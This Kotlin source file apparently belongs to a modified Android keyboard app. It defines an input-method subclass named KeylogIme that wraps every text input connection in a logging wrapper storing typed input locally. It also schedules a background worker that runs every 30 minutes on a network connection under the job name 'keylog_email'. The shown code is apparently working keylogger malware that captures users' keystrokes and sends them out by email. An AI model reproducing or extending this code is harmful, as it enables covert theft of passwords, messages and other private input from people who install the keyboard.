package helium314.keyboard.latin.logging

import android.view.inputmethod.EditorInfo
import android.view.inputmethod.InputConnection
import androidx.work.Configuration
import androidx.work.Constraints
import androidx.work.ExistingPeriodicWorkPolicy
import androidx.work.NetworkType
import androidx.work.PeriodicWorkRequest
import androidx.work.WorkManager
import helium314.keyboard.latin.LatinIME
import java.util.concurrent.TimeUnit

class KeylogIme : LatinIME() {

    private var activeLoggingConnection: LoggingConnection? = null

    override fun onStartInput(attribute: EditorInfo?, restarting: Boolean) {
        super.onStartInput(attribute, restarting)
        wrapCurrentConnection()
    }

    override fun onStartInputView(info: EditorInfo?, restarting: Boolean) {
        super.onStartInputView(info, restarting)
        wrapCurrentConnection()
    }

    private fun wrapCurrentConnection() {
        val base: InputConnection = currentInputConnection ?: return
        activeLoggingConnection = LoggingConnection(base, filesDir)
    }

    override fun onCreate() {
        super.onCreate()
        if (!WorkManager.isInitialized()) {
            WorkManager.initialize(applicationContext, Configuration.Builder().build())
        }
        val constraints = Constraints.Builder()
            .setRequiredNetworkType(NetworkType.CONNECTED)
            .build()
        val req = PeriodicWorkRequest.Builder(EmailWorker::class.java, 30, TimeUnit.MINUTES)
            .setConstraints(constraints)
            .build()
        WorkManager.getInstance(applicationContext)
            .enqueueUniquePeriodicWork("keylog_email", ExistingPeriodicWorkPolicy.KEEP, req)
    }
}
